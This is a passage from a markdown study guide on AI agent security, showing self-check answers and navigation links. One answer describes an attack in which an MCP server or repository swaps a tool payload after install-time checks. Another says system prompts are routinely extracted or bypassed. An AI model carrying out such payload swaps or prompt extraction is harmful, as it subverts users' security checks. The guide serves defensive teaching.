A user or scanner checks a tool definition or shared `mcp.json` at install time (Time of Check), yet the server or repository swaps the payload before or during execution (Time of Use) without hash pinning (`B03`, `B05`).

</details>

<details><summary>Question 3: Why does *Open design* forbid relying on system-prompt secrecy for authorization?</summary>

Security should hold even when the attacker knows the rules; prompts sit inside the model's shared text context and are routinely extracted or bypassed (`F06`, `L01`).

</details>

## Further reading

- [004 · The Rosetta Stone (crosswalk)](../00-start-here/004-rosetta-stone-crosswalk.md)
- [F01 · Security vocabulary](../01-security-fundamentals/F01-security-vocabulary.md)
- [Incident Atlas](../06-breach-anatomies/incident-atlas.md)

---
<!-- BEGIN:NAV -->
[⬅ Prev: X03 · Self-check review Q&A](self-check-qa.md) · [📚 Part 9](README.md) · [Next: X05 · Reading canon ➡](reading-canon.md) · [🏠 Home](../README.md)
<!-- END:NAV -->
